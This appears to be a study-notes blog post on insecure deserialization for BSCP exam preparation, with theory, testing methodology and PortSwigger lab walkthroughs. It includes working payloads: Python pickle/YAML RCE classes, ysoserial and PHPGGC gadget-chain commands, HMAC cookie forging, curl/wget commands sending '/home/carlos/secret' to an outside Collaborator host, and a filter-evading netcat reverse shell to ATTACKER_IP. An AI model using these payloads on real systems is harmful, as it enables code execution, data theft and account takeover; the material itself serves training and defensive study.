---
title: "Insecure Desirilization"
date: 2026-12-26
draft: false
description: "Theory, testing methodology, bypass techniques and PortSwigger Insecure Desirilization lab write-ups for BSCP exam preparation."
tags:
  - web
  - bscp
  - labs
categories:
  - methodology
---

## Description

**Insecure deserialization** is a vulnerability that occurs when an application deserializes data controlled by an attacker. Serialization is the process of converting an in-memory object into a stream of bytes (or a string) so it can be stored or transmitted. Deserialization is the reverse process: rebuilding the original object from that data.

Many object-oriented languages provide native serialization libraries, including PHP, Java, Python, Ruby, and C#/.NET. If an application passes user-controlled data to one of these deserializers, an attacker can:

- **Tamper with object properties** - for example, change a serialized `admin=false` field to `admin=true` or change a role from `user` to `admin`.
- **Inject a different object type** - supply a serialized object of another class that is already loaded by the application.
- **Trigger magic methods / callbacks** - methods such as PHP's `__wakeup()` or `__destruct()` run automatically during or after deserialization.
- **Use a gadget chain** - combine normal classes already present in the application or its libraries so that deserialization eventually reaches a dangerous operation such as `system()`, `exec()`, `unlink()`, or `file_get_contents()`.

Insecure deserialization is classified under **OWASP Top 10 A08:2021 - Software and Data Integrity Failures**. Although deserialization attacks have been known since 2011, they became widely known after the 2015 "marshalling pickles" talk by `@frohoff` and `@gebl` and the 2016 "Java Deserialization Apocalypse", which also popularized the `ysoserial` tool.

### Where Serialized Data Appears

Serialized data is not limited to cookies. During testing, look for it in:

- Session cookies, "remember me" cookies, and preference cookies such as `session` or `admin-prefs`
- Hidden form fields, query parameters, and JSON/API request bodies
- Import/export settings, save/load state, cart, and game-progress features
- Profile fields such as `avatar_link` that are stored inside a serialized object
- Signed serialized cookies that contain a separate HMAC/signature field
- PHP PHAR archives whose metadata is deserialized by filesystem functions using `phar://`
- Java serialized blobs in RMI/JMS, web session cookies, and `.NET` ViewState

### What Makes It Exploitable

Exploitation usually requires the following chain:

1. Attacker-controlled data reaches a deserialization function.
2. The attacker can modify the serialized values, or create an object of a class available to the target.
3. A useful method is invoked automatically during/after deserialization, or a gadget chain can be built from classes on the classpath.
4. The resulting behavior provides a security impact - for example, privilege escalation, arbitrary file deletion, file read, or command execution.

### Serialized Data Signatures

| Language / Library | Deserialization entry point | Common signature | Typical tooling |
| :-- | :-- | :-- | :-- |
| **PHP** | `unserialize()` | Text starts with `O:4:"...` or `a:3:{...`; Base64 often starts with `Tzo` or `YT` | Manual payloads, [PHPGGC](https://github.com/ambionics/phpggc) |
| **Python Pickle** | `pickle.loads()` | Protocol 0 is text; protocol 1-5 starts with `80 01` ... `80 05`; protocol 4 is `80 04 95` and Base64 often starts with `gAS` | Custom `__reduce__` script, [PEAS](https://github.com/j0lt-github/python-deserialization-attack-payload-generator) |
| **Python JSONPickle** | `jsonpickle.decode()` | JSON with `"py/reduce"`, `"py/object"`, or `"py/function"` keys | Custom script, PEAS |
| **Python PyYAML / ruamel.yaml** | `yaml.load()` | YAML with tags such as `!!python/object/apply` | Custom script, PEAS |
| **Java** | `ObjectInputStream.readObject()` | Hex `AC ED 00 05`; Base64 starts with `rO0AB` | [ysoserial](https://github.com/frohoff/ysoserial), Java Deserialization Scanner |
| **Ruby** | `Marshal.load()` | Hex `04 08`; Base64 starts with `BAh` | Documented gadget-chain script, Ruby 2.x/3.x payloads |
| **C# / .NET** | `BinaryFormatter.Deserialize()` | Hex `00 01 00 00 00 FF FF FF FF`; Base64 starts with `AAEAAAD/////` | ysoserial.net, Freddy |
| **PHP PHAR** | Filesystem function with `phar://` | Archive metadata is serialized PHP data | PHPGGC with `-p phar` |

### PHP Serialization Basics

PHP serialization is human-readable. The basic type markers are:

| Marker | Meaning | Example |
| :-- | :-- | :-- |
| `a` | Array | `a:3:{...}` |
| `O` | Object | `O:4:"User":2:{...}` |
| `s` | String with a byte length | `s:6:"wiener";` |
| `i` | Integer | `i:0;` |
| `b` | Boolean | `b:0;` or `b:1;` |
| `d` | Float/double | `d:7.77;` |
| `N` | Null | `N;` |

Example array:

```text
a:3:{i:0;s:3:"HTB";i:1;i:123;i:2;d:7.77;}
```

Example object from the PortSwigger labs:

```text
O:4:"User":2:{s:8:"username";s:6:"wiener";s:5:"admin";b:0;}
```

This means: an object of class `User` with two properties, `username` (string, length 6, value `wiener`) and `admin` (boolean `0`). When editing PHP serialized data manually, the string lengths must be exact - changing `wiener` to `administrator` requires changing `s:6` to `s:13`.

### PHP Magic Methods

Deserialization can trigger magic methods automatically. Important examples are:

| Method | Trigger |
| :-- | :-- |
| `__construct()` | Called when a new object is created with `new` |
| `__toString()` | Called when an object is used as a string |
| `__call()` / `__callStatic()` | Called when an inaccessible method is invoked |
| `__get()` / `__set()` | Called when reading/writing an inaccessible property |
| `__isset()` / `__unset()` | Called on inaccessible properties with `isset()` / `unset()` |
| `__clone()` | Called when an object is cloned |
| `__invoke()` | Called when an object is invoked like a function |
| `__sleep()` / `__serialize()` | Called during serialization |
| `__wakeup()` / `__unserialize()` | Called during deserialization (`__unserialize()` takes precedence on PHP 7.4+) |
| `__destruct()` | Called when the object is destroyed, usually at the end of the request |
| `__debugInfo()` | Called when `var_dump()` is used on the object |

For exploitation, focus on `__wakeup()`, `__unserialize()`, `__destruct()`, `__toString()`, `__get()`, and `__invoke()`. A simple magic method that calls `file_exists()` and `unlink()` on a controllable property is enough for arbitrary file deletion, as in the `CustomTemplate` lab.

### Python Serialization Basics

`pickle` is Python's native serialization format. A pickle is not just passive data - it is a program consisting of opcodes for the **Pickle Machine (PM)**. The PM has a stack and a memo (a long-term object store), and it executes the opcodes to reconstruct objects on the stack.

For example, protocol 4 starts with the bytes `80 04 95` (`PROTO 4` and `FRAME`), pushes objects onto the stack, and ends with the `.` (`STOP`) opcode.

The dangerous feature is `__reduce__()`. When an object is pickled, `__reduce__()` can return a callable and a tuple of arguments. During unpickling, Python calls that callable with those arguments, which allows arbitrary function calls such as `os.system`:

```python
import pickle
import base64
import os

class RCE:
    def __reduce__(self):
        return os.system, ("id",)

payload = base64.b64encode(pickle.dumps(RCE())).decode()
print(payload)
```

The same idea applies to `jsonpickle` and PyYAML/ruamel.yaml:

```python
import jsonpickle
import os

class RCE:
    def __reduce__(self):
        return os.system, ("id",)

exploit = jsonpickle.encode(RCE())
print(exploit)
# {"py/reduce": [{"py/function": "posix.system"}, {"py/tuple": ["id"]}]}
```

```python
import yaml
import os

class RCE:
    def __reduce__(self):
        return os.system, ("id",)

pm = yaml.dump(RCE())
yaml.load(pm)
```

Python defaults to protocol 4 since Python 3.8. Protocol headers are useful for black-box identification:

- Protocol 0: printable text ending with `.`
- Protocol 1: hex `80 01`
- Protocol 2: hex `80 02`
- Protocol 3: hex `80 03` (default in Python 3.0-3.7)
- Protocol 4: hex `80 04 95` (default in Python 3.8+)
- Protocol 5: hex `80 05 95`

### Java Serialization Basics

Java serialization uses `ObjectOutputStream` and `ObjectInputStream`. A serialized object starts with the magic bytes `AC ED 00 05`, which appear as `rO0AB...` when Base64 encoded.

Java deserialization is dangerous because `ObjectInputStream.readObject()` does more than copy data: it reconstructs live Java objects and can invoke methods such as `readObject()`, `readResolve()`, and methods inside classes already present on the classpath. Libraries such as Apache Commons Collections contain classes that can be chained into a **gadget chain** that eventually calls `Runtime.getRuntime().exec()` or `ProcessBuilder.start()`.

When testing Java, identify:

- The library and version on the classpath (the lab description or error messages often reveal it).
- Whether the application expects a specific class such as `AccessTokenUser`.
- Which `ysoserial` chain matches the library (for example, `CommonsCollections4` for commons-collections4 4.x, or `CommonsCollections2` for another commons-collections4 chain).

Java 16 and above blocks access to internal packages by default, so `ysoserial` may need `--add-opens` flags. The `DingyShark` notes also recommend Java JDK 11+ and the **Java Deserialization Scanner** Burp extension.

### Ruby Serialization Basics

Ruby's `Marshal.dump()` output starts with the bytes `04 08` (version 4.8), which appear as `BAh...` in Base64. The `Marshal.load()` method reconstructs arbitrary Ruby objects and sets their instance variables; it can also invoke methods such as `marshal_load()` and `init_with()`.

A Ruby cookie from the PortSwigger lab decodes to an object like:

```ruby
\x04\x08o:\tUser\x07:\x0e@usernameI"\x0bwiener\x06:\x06EF:\x12@access_tokenI"%kc4kpcrnhojdgq3d70s3uax1h3k2szjc\x06;\x07F\n
```

This is a `User` object with `@username = "wiener"` and `@access_token = "..."`. If the application calls `Marshal.load()` on a user-controlled cookie, an attacker can craft an object graph using Ruby/RubyGems classes that reaches `Kernel.system()` or similar.

Ruby gadget chains are version-dependent. The older `Gem::StubSpecification` chain stopped working on Ruby 2.7, while the "Universal Deserialisation Gadget for Ruby 2.x-3.x" chain published by William Bowling (`vakzz`) works against Ruby 2.7. The server traceback in the lab reveals `/usr/lib/ruby/2.7.0/...`, which confirms the target version.

### PHP PHAR Deserialization

A **PHAR** is a PHP archive similar to a JAR file. It can contain PHP code and arbitrary **metadata**, which is stored as a serialized PHP value. Before PHP 8.0, PHP automatically deserializes PHAR metadata when parsing a `phar://` URL, even if the application never calls `unserialize()` directly.

Any filesystem function can trigger it if the attacker controls the path:

```php
file_exists($_GET['file']);
file_get_contents($_GET['file']);
fopen($_GET['file'], 'r');
```

If an upload feature lets you place a PHAR archive on disk (even with a `.jpg` extension) and another feature accepts an arbitrary path, you can supply:

```text
phar://uploads/<random>.jpg
```

PHPGGC can create PHAR payloads directly:

```bash
phpggc -p phar Laravel/RCE9 system 'id' -o exploit.phar
```

When creating a PHAR locally, `phar.readonly` must be disabled in `php.ini` (`phar.readonly = Off`). On PHP 8.0+ this automatic metadata deserialization is disabled by default, but PHP 7 remains common enough that PHAR deserialization is still worth testing.

## Impact

| Impact | Mechanism | Example |
| :-- | :-- | :-- |
| **Authentication bypass / privilege escalation** | Modify `admin`, `role`, `access_token`, or similar properties in a serialized session object | Change `admin:0` to `admin:1` or use PHP type juggling to bypass a token check |
| **Account takeover** | Tamper with user identity or token properties; leak another user's serialized session | Set `username=administrator` in a session cookie |
| **Arbitrary file deletion** | Trigger a method or application function that unlinks a file path from the deserialized object | Set `avatar_link` or `lock_file_path` to `/home/carlos/morale.txt` and trigger deletion |
| **Remote code execution (RCE)** | Use a gadget chain to reach `Runtime.exec`, `Kernel.system`, `os.system`, or `system()` | `ysoserial`, PHPGGC, vakzz Ruby chain, Python `__reduce__` |
| **File read / exfiltration** | Gadget chain or object method reads files; exfiltrate the contents out-of-band | botesjuan's practice exam: `wget http://OASTIFY.COM --post-file=/home/carlos/secret` |
| **XSS / SQLi / SSRF** | Deserialized object values flow into a sink, or magic methods build queries/requests | HTB Academy: `UserSettings` name reflected unescaped in Blade; SQLi in `UserModel.__get()` |
| **Denial of service** | Deserializing deeply nested, recursive, or resource-heavy objects triggers excessive CPU/memory use | Recursive object graphs or expensive magic methods |
| **Signature / integrity bypass** | Leaked signing keys allow an attacker to sign arbitrary malicious serialized objects | `SECRET_KEY` leaked via `/cgi-bin/phpinfo.php` in the Symfony lab |

In the BSCP labs the objective is usually one of:

- Read the contents of `/home/carlos/secret`
- Delete `/home/carlos/morale.txt`
- Gain administrative access and delete user `carlos`

For BSCP exam preparation, always identify the **simplest route** first: tamper with an existing serialized object before trying to build a full RCE gadget chain.

## How to Identify & Test (Exam)

### 1. White-Box Identification

When source code is available, grep/search for dangerous deserialization functions and magic methods:

| Language | Functions to search for |
| :-- | :-- |
| PHP | `unserialize()`, `serialize()`, `phar://`, `file_exists()`, `file_get_contents()`, `unlink()`, `__wakeup()`, `__unserialize()`, `__destruct()` |
| Python | `pickle.loads()`, `pickle.load()`, `jsonpickle.decode()`, `yaml.load()`, `yaml.unsafe_load()`, `__reduce__()` |
| Java | `ObjectInputStream.readObject()`, `readUnshared()`, `XMLDecoder.readObject()`, `XStream.fromXML()` |
| Ruby | `Marshal.load()`, `Marshal.restore()`, `YAML.load()`, `Psych.load()` |
| C# / .NET | `BinaryFormatter.Deserialize()`, `NetDataContractSerializer`, `LosFormatter`, `JavaScriptSerializer` |

Useful white-box checks:

- Look for **import/export**, save/load, preference, avatar, or "remember me" functionality that accepts serialized data.
- Search for **backup/source-disclosure files** such as `file.php~`, `file.php.bak`, `.old`, or editor swap files. The `CustomTemplate.php~` lab file reveals the entire class and its `__destruct()` method.
- Inspect class definitions for magic methods that call dangerous functions with object properties.
- Note framework and version information (`composer.json`, `package.json`, error pages, `phpinfo.php`).
- Check whether the serialized input is signed, encrypted, or filtered, and whether the key can leak through a debug endpoint.

### 2. Black-Box Identification

Look for encoded or binary values in cookies, parameters, hidden inputs, API responses, and storage:

| Observation | Likely format |
| :-- | :-- |
| Base64 beginning with `Tzo0Oi` / decoded `O:4:"` | PHP object |
| Base64 beginning with `YT` / decoded `a:` | PHP array |
| Base64 beginning with `rO0AB` / hex `AC ED 00 05` | Java serialization |
| Hex `04 08` / Base64 beginning with `BAh` | Ruby Marshal |
| Hex `80 04 95` / Base64 beginning with `gAS` | Python Pickle (protocol 4) |
| Base64 beginning with `AAEAAAD/////` | .NET BinaryFormatter |
| JSON with `"token"` + `"sig_hmac_sha1"` (or similar) | Signed serialized PHP token |
| `%3D%3D` at the end of a Base64 value | URL-encoded Base64 cookie |

Practical workflow in Burp:

1. Log in and inspect every cookie and hidden field in **Proxy -> HTTP history**.
2. In **Repeater**, select values and use **Inspector** or **Decoder** to Base64-decode and URL-decode them.
3. Try a harmless edit (for example, change `wiener` to `administrator`, keeping the string length correct) and compare responses/errors.
4. Use **Java Deserialization Scanner** or **Freddy** as a detection hint for Java/.NET blobs, but verify manually.
5. Look for scanner findings on cookie names such as `session` or `admin-prefs`. In botesjuan's BSCP practice exam notes, the scanner identified a serialized `admin-prefs` cookie, which was then exploited with `ysoserial` and a Burp Collaborator payload.
6. For signed cookies, intentionally corrupt a byte to trigger error messages that reveal the framework, version, and debug file paths.
7. For PHP, check for source disclosure using `~`, `.bak`, and sitemap/comments references.

### 3. Testing Methodology / Exam Route

| Phase | Action | Typical time box |
| :-- | :-- | :-- |
| 0. Inventory | Browse the app, log in, inspect cookies, hidden fields, import/export, avatar/profile, and admin-only features | 3-5 min |
| 1. Decode | URL-decode and Base64-decode suspicious values; identify language/format from signatures | 2-3 min |
| 2. Understand | Determine class name, properties, backend framework, and any signature/filter | 3-5 min |
| 3. Simple tampering | Try direct property edits: `admin`, `role`, `username`, `access_token`, file paths | 5 min |
| 4. Source/classes | Find source disclosure, magic methods, loaded libraries, versions, debug endpoints | 5-10 min |
| 5. Chain or signing | Generate a gadget chain with ysoserial/PHPGGC/custom script, or leak the HMAC key and sign the payload | 10-20 min |
| 6. Deliver & verify | Send the payload, check for solved banner, file effect, OOB Collaborator hit, or error/traceback | 2-5 min |

#### Decision guide

- **PHP cookie with simple properties** -> modify properties; try loose comparison/type juggling; check application functionality such as avatar deletion.
- **PHP source disclosure + magic method** -> craft a serialized object of that class with attacker-controlled properties.
- **PHP framework recognized (Symfony, Laravel, etc.)** -> use PHPGGC gadget chains matching the framework version.
- **PHP cookie signed with HMAC** -> look for leaked `SECRET_KEY`, `phpinfo()`, debug pages, or source code; then sign your own token.
- **Java cookie starting with `rO0`** -> identify library/version; use ysoserial; Base64/URL-encode (and optionally gzip) the payload.
- **Ruby cookie starting with `BAh`** -> identify Ruby version from tracebacks; use a matching documented Marshal gadget chain.
- **Python pickle / JSONPickle / YAML** -> define `__reduce__` with `os.system` or another callable; test locally; bypass blacklists.
- **PHP upload + arbitrary file path** -> test PHAR metadata deserialization via `phar://`.
- **Unexpected 500 after sending a payload** -> the gadget chain may have executed before the application failed on the wrong object type; verify the file action or OOB callback.

## Exploitation Techniques

### 1. Direct Property Tampering (PHP)

The simplest insecure deserialization vulnerability is when the application trusts serialized property values without integrity protection.

Given a cookie:

```text
O:4:"User":2:{s:8:"username";s:6:"wiener";s:5:"admin";b:0;}
```

Change the admin flag:

```text
O:4:"User":2:{s:8:"username";s:6:"wiener";s:5:"admin";b:1;}
```

Re-encode it in Base64 and replace the `session` cookie. If the application checks `$user->admin`, the attacker is now an administrator.

Always preserve exact PHP string lengths when changing values:

- `wiener` = 6 characters -> `s:6:"wiener";`
- `administrator` = 13 characters -> `s:13:"administrator";`
- `/home/carlos/morale.txt` = 23 characters -> `s:23:"/home/carlos/morale.txt";`

### 2. Type Juggling / Loose Comparison

Some PHP applications compare values with `==` (loose comparison) instead of `===` (strict comparison). In older PHP/lab contexts, PHP converts a non-numeric string to `0` when comparing it with an integer, so a serialized integer `0` can match a secret non-numeric string token.

If the code behaves like:

```php
$user = unserialize($_COOKIE['session']);
if ($user->username == 'administrator' && $user->access_token == $expected_admin_token) {
    // grant admin access
}
```

You can try:

```text
O:4:"User":2:{s:8:"username";s:13:"administrator";s:12:"access_token";i:0;}
```

Here `access_token` is changed from a string (`s`) to an integer (`i`). The first check passes because the username is `administrator`; the second check may pass due to loose type juggling between integer `0` and the non-numeric token string.

Note: PHP 8 changed string-to-number comparison behavior, so this trick is version-dependent. In the PortSwigger lab the target's PHP version/context allows it. Look for `==`, `in_array()` without strict mode, `strcmp()` edge cases, and similar loose comparisons in source code.

### 3. Abuse Application Functionality

Even without a gadget chain, a serialized object may contain a path used by normal application functionality. In the avatar lab, the serialized `User` object contains:

```text
s:11:"avatar_link";s:19:"users/wiener/avatar";
```

The application deletes the file referenced by `avatar_link` when the user deletes their account. Changing the path to `/home/carlos/morale.txt` makes the normal "delete account" feature delete Carlos's file instead.

General approach:

1. Map every property in the serialized object to an application feature.
2. Look for file path fields (`avatar_link`, `template_file_path`, `lock_file_path`, `cache_path`, upload paths).
3. Look for roles, flags, balance/credits, redirect URLs, or email fields.
4. Trigger the endpoint that acts on the property (for example, `POST /my-account/delete`).

### 4. PHP Object Injection and Source Disclosure

If you can inject an object of an arbitrary class already loaded by the application, look for magic methods that act on attacker-controlled properties.

In the `CustomTemplate` lab:

1. Find a reference to `/libs/CustomTemplate.php` in site content/sitemap.
2. Request `/libs/CustomTemplate.php~` to read the backup source file.
3. Inspect the class:

```php
class CustomTemplate {
    private $template_file_path;
    private $lock_file_path;

    public function __construct($template_file_path) {
        $this->template_file_path = $template_file_path;
        $this->lock_file_path = $template_file_path . ".lock";
    }

    function __destruct() {
        // Carlos thought this would be a good idea
        if (file_exists($this->lock_file_path)) {
            unlink($this->lock_file_path);
        }
    }
}
```

The vulnerable part is `__destruct()`. It runs automatically when the object is destroyed at the end of the request. It checks whether `$this->lock_file_path` exists and then calls `unlink()` on that path. Since we control `lock_file_path` after deserialization, we can point it at `/home/carlos/morale.txt`. The file exists, so `unlink()` deletes it. We do not need to set `template_file_path` because the destructor only uses `lock_file_path`.

`__destruct()` is triggered even when the object is not the `User` class the application expects, and the resulting error/500 response may still indicate success because the file has already been deleted.

### 5. PHP Pre-Built Gadget Chains and Signed Cookies

Real applications rarely have a convenient `__destruct()` that directly calls `unlink()` on a property. Instead, frameworks and libraries contain many small methods that can be chained together. **PHPGGC** automates this for common frameworks.

Workflow:

1. Identify the framework and version from errors, source code, or leaked debug pages:
   - Corrupt a signed token to trigger an error such as `Symfony Version: 4.3.6`.
   - Look for developer comments pointing to `/cgi-bin/phpinfo.php`.
   - Request the debug page to leak environment variables including `SECRET_KEY`.
2. List relevant gadget chains:

```bash
php phpggc -l | grep -i symfony
```

3. Generate a payload for a compatible chain:

```bash
php phpggc Symfony/RCE4 exec 'rm /home/carlos/morale.txt' | base64 -w 0
```

4. If the token is signed, recreate the signature format. In the PHP lab the cookie is URL-encoded JSON:

```json
{"token":"<base64-serialized-object>","sig_hmac_sha1":"<hmac-sha1>"}
```

The HMAC is calculated over the exact `token` string using the leaked `SECRET_KEY`:

```php
<?php
$object = "BASE64-FROM-PHPGGC";
$secretKey = "LEAKED-SECRET-KEY-FROM-PHPINFO.PHP";
$cookie = urlencode('{"token":"' . $object . '","sig_hmac_sha1":"' . hash_hmac('sha1', $object, $secretKey) . '"}');
echo $cookie;
?>
```

Python equivalent:

```python
import hmac, hashlib, json, urllib.parse

token = open("phpggc_payload.b64").read().strip()
secret = "LEAKED-SECRET-KEY"

sig = hmac.new(secret.encode(), token.encode(), hashlib.sha1).hexdigest()
cookie = json.dumps({"token": token, "sig_hmac_sha1": sig}, separators=(",", ":"))
print(urllib.parse.quote(cookie, safe=""))
```

Important details:

- The Base64 token must be signed exactly as it will be sent. PHPGGC output may include a trailing newline (`Cg==`); that newline is part of the token string if it is included.
- Verify the signing scheme against the original cookie before sending the malicious one.
- A leaked signing key completely defeats the signature protection.
- A 500 response is normal after the object is deserialized because the application expects a `User` object but receives a gadget-chain object.

### 6. Java Deserialization and Gadget Chains

Useful checks and tools:

- Cookie begins with `rO0AB` (Base64) or `AC ED 00 05` (hex).
- Decode it and inspect class names; for example, the Java lab reveals `AccessTokenUser`.
- The lab description or classpath tells you which library is available (for example, Apache Commons Collections).
- Install/use `ysoserial` and generate a chain compatible with the library version.

Example:

```bash
# Java 16+ requires --add-opens flags
java --add-opens=java.xml/com.sun.org.apache.xalan.internal.xsltc.trax=ALL-UNNAMED \
     --add-opens=java.xml/com.sun.org.apache.xalan.internal.xsltc.runtime=ALL-UNNAMED \
     --add-opens=java.base/java.net=ALL-UNNAMED \
     --add-opens=java.base/java.util=ALL-UNNAMED \
     -jar ysoserial-all.jar CommonsCollections4 'rm /home/carlos/morale.txt' | base64 -w 0

# Java 15 and below
java -jar ysoserial-all.jar CommonsCollections4 'rm /home/carlos/morale.txt' | base64 -w 0
```

To call a remote listener or exfiltrate a file in the exam, use a Collaborator payload such as:

```bash
java -jar ysoserial-all.jar CommonsCollections4 'curl http://OASTIFY.COM/$(cat /home/carlos/secret)' | base64 -w 0
```

Or, per botesjuan's notes:

```bash
java -jar /opt/ysoserial/ysoserial.jar CommonsCollections4 'wget http://OASTIFY.COM --post-file=/home/carlos/secret' | base64 -w 0
```

DingyShark's notes also mention gzip compression before Base64 when a cookie/body has length or character constraints:

```bash
java -jar ysoserial-all.jar CommonsCollections2 "rm /home/carlos/morale.txt" | gzip -f | base64 -w 0
```

After generating the payload:

- URL-encode `+`, `/`, and `=` characters if the cookie parser is strict.
- Replace the `session` cookie value in Burp Repeater and send the request.
- If the response is 500, check whether the command still executed; deserialization happens before the application notices the unexpected object type.
- Try other chain names if the first fails: `CommonsCollections2`/`4` for commons-collections4, and `CommonsCollections1`, `3`, `5`, `6`, or `7` for commons-collections 3.x. The exact chain must match the classpath and Java version.

Simplified chain concept:

```text
ObjectInputStream.readObject()
  -> PriorityQueue.readObject()
  -> TransformingComparator.compare()
  -> ChainedTransformer.transform()
  -> ConstantTransformer / InvokerTransformer
  -> Runtime.getRuntime().exec("rm /home/carlos/morale.txt")
```

### 7. Ruby Marshal Gadget Chains

Ruby `Marshal.load()` deserialization is exploitable when a gadget chain exists among Ruby/RubyGems classes. The labs use the documented `vakzz` chain ("Universal Deserialisation Gadget for Ruby 2.x-3.x").

Workflow:

1. Login and inspect the `session` cookie. Base64-decoding it shows the Marshal header `04 08` (`BAh...` in Base64).
2. Search for "ruby deserialization gadget chain" and compare versions:
   - Older `Gem::StubSpecification` chain may be patched on Ruby 2.7.
   - `vakzz` universal chain works on Ruby 2.x-3.x (including the lab's Ruby 2.7).
3. Use the generator script from the article (or the version included in the lab write-up) to build a payload for the target command.
4. Run the script with a Ruby version matching the target, Base64-encode the Marshal output, and place it in the `session` cookie.
5. A 500 response with a traceback including `Gem::Requirement#marshal_load` -> `Gem::Package::TarReader#each` -> ... -> `Kernel.system` confirms the chain fired. The command runs before the malformed object causes the final `TypeError`.

### 8. Python Deserialization Attacks

There is no tool as dominant as PHPGGC or ysoserial for Python, but Pickle payloads are simple and well documented.

#### Pickle RCE

```python
import pickle
import base64
import os

class RCE:
    def __reduce__(self):
        return os.system, ("id",)

payload = base64.b64encode(pickle.dumps(RCE())).decode()
print(payload)
```

If a blacklist filters words such as `subprocess`, `/bin/sh`, `bash`, `nc`, or `Popen`, switch to `os.system` and bypass literal filters with shell quoting:

```python
class RCE:
    def __reduce__(self):
        return os.system, ("n''c -nv ATTACKER_IP 9999 -e /bin/s''h",)
```

#### JSONPickle

```python
import jsonpickle
import os

class RCE:
    def __reduce__(self):
        return os.system, ("id",)

payload = jsonpickle.encode(RCE())
print(payload)
# {"py/reduce": [{"py/function": "posix.system"}, {"py/tuple": ["id"]}]}
```

#### YAML (PyYAML / ruamel.yaml)

```python
import yaml
import os

class RCE:
    def __reduce__(self):
        return os.system, ("id",)

payload = yaml.dump(RCE())
# vulnerable code: yaml.load(payload)
```

The **PEAS** tool can generate Pickle, JSONPickle, PyYAML, and ruamel.yaml payloads. If its generated payload is blocked by a blacklist (for example, because it uses `subprocess.Popen`), modify the generator or create the payload manually with `os.system`.

### 9. PHAR Deserialization

1. Identify an upload feature that lets you store arbitrary bytes on disk (for example, a profile picture with a random `.jpg` name).
2. Identify a filesystem operation with attacker-controlled path input (`file_exists()`, `file_get_contents()`, `fopen()`, `is_file()`, `unlink()`, etc.).
3. Create a PHAR with serialized metadata containing your gadget chain or magic-method payload.
4. Upload the PHAR (it can be disguised as an image).
5. Request the vulnerable path using `phar://uploads/<file>`.

Example PHP generator:

```php
<?php
include('UserSettings.php');

$phar = new Phar("exploit.phar");
$phar->startBuffering();
$phar->addFromString('0', '');
$phar->setStub("<?php __HALT_COMPILER(); ?>");
$phar->setMetadata(new \App\Helpers\UserSettings('PAYLOAD', 'attacker@example.com', 'hash', 'default.jpg'));
$phar->stopBuffering();
```

Or generate it with PHPGGC:

```bash
phpggc -p phar Laravel/RCE9 system 'id' -o exploit.phar
```

Common error while generating locally:

```text
UnexpectedValueException: creating archive "exploit.phar" disabled by the php.ini setting phar.readonly
```

Fix by setting `phar.readonly = Off` in the PHP configuration used to build the archive.

## Bypass Techniques & Common Pitfalls

| Constraint / obstacle | Bypass or workaround |
| :-- | :-- |
| **PHP `==` comparison** | Change the serialized value's type (for example string -> integer `i:0`) to trigger type juggling in older PHP contexts |
| **String length validation** | Recalculate every PHP string length exactly after editing; count bytes, not characters |
| **Signed serialized cookie** | Look for leaked signing keys (`phpinfo.php`, debug pages, source code, environment variables); verify the HMAC algorithm and sign the exact token bytes |
| **Source code unavailable** | Use backup/source-disclosure tricks (`file.php~`, `.bak`, `.old`), framework error pages, debug endpoints, and comments in sitemaps/JavaScript |
| **Blacklisted command words** | Use shell quoting (`n''c`, `/bin/s''h`), alternate functions (`os.system` instead of `subprocess.Popen`), or encoded payloads |
| **Java payload errors** | Use JDK 11 or add `--add-opens` flags on Java 16+; match the ysoserial chain to the library version; try gzip + Base64 if needed |
| **Ruby chain fails** | Match the gadget chain to the Ruby version; Ruby 2.7 requires the universal chain, not the patched `Gem::StubSpecification` chain |
| **PHP 8 behavior changes** | Type juggling changed in PHP 8; PHAR metadata is not automatically deserialized by default since PHP 8.0; `__unserialize()` overrides `__wakeup()` on PHP 7.4+ |
| **URL encoding breaks Base64** | URL-encode `+`, `/`, `=`, and any special characters; ensure the server decodes exactly once |
| **Trailing newline issue** | PHPGGC Base64 output may include a newline (`Cg==`); include or strip it consistently in both the token and HMAC calculation |
| **500 error after exploit** | Do not assume failure; check whether the command/file action already ran or whether an OOB callback arrived |
| **Need to exfiltrate a file** | Use OOB with `curl`/`wget` or DNS, a reverse shell, or a Collaborator payload; in the exam prefer reading `/home/carlos/secret` and exfiltrating out-of-band |
| **Scanner misses a serialized blob** | Decode manually; use the `Decoder`/`Inspector` tabs and look for known signatures; scanners are hints, not proof |

### Encoding Layers to Check

Before concluding a value is not serialized, peel back the layers:

1. **URL encoding** - `%3D`, `%2B`, `%2F`, `%3A`, `%7B`
2. **Base64** - standard or URL-safe, with or without padding
3. **gzip/deflate** - some Java and PHP cookies compress the serialized bytes first
4. **JSON wrapper** - for example `{"token":"...","sig_hmac_sha1":"..."}`
5. **Hex** - `AC ED 00 05`, `04 08`, `80 04 95`

## BSCP Exam Preparation

**Ready-to-use lab and exam-safe payloads are available in [BSCP Exam Preparation Payloads](/payloads/BSCP_Exam_Preparation/#insecure-deserialization).**

### Approach

From the BSCP roadmap and the exam-study notes, the recommended approach is:

1. **Do the PortSwigger deserialization labs twice** - once while writing up the solution, then again while taking notes you can review before the exam.
2. **Prioritise the lab patterns**:
   - PHP object property tampering and type juggling
   - Abuse of application functionality (file deletion via serialized path)
   - PHP object injection via source disclosure and magic methods
   - PHPGGC pre-built chains and HMAC signing
   - Java `ysoserial` chains
   - Ruby documented Marshal gadget chains
3. **Practice the scanner workflow** - install Java Deserialization Scanner and use it as a hint, but always confirm manually.
4. **Prepare commands and scripts in advance**:
   - `ysoserial-all.jar` with the right Java version/flags
   - `phpggc` and a signing script for HMAC-SHA1 cookies
   - Python `pickle`/`jsonpickle`/YAML generators
   - Ruby gadget-chain generator (run in a matching Ruby container if Ruby is not installed locally)
   - OOB listener/Collaborator payload for file exfiltration
5. **In the exam, read the source code** when available to identify `unserialize()` or other deserialization sinks. botesjuan's notes specifically point out that for the Symfony/PHP gadget-chain scenario you should not simply use a destructive lab payload; identify `unserialize()` in source code and use PHPGGC to extract content out-of-band.
6. **Do not stop at a 500 error** - check OOB interactions and whether the target file was deleted/read.

### BSCP Exam Tips

- **py-us3r BSCP Roadmap** lists these three core deserialization labs for exam preparation:
  - Arbitrary object injection in PHP
  - Exploiting Java deserialization with Apache Commons
  - Exploiting PHP deserialization with a pre-built gadget chain
- **DingyShark's notes** recommend:
  - Java Deserialization Scanner for Burp Suite
  - `ysoserial` with JDK 11 or newer
  - `CommonsCollections` chains and gzip/Base64 encoding when needed
  - Remember the Ruby chain from `devcraft.io` for the Ruby lab
- **botesjuan's exam study notes** highlight:
  - The BSCP practice-exam `admin-prefs` cookie is a Java serialized value; use the scanner and `ysoserial` to test with an OASTIFY Collaborator payload.
  - For the Symfony PHP lab: leak `SECRET_KEY` from `/cgi-bin/phpinfo.php`, identify Symfony version from the invalid-signature error (`Symfony Version: 4.3.6`), generate `phpggc Symfony/RCE4`, and sign the Base64 token with HMAC-SHA1.
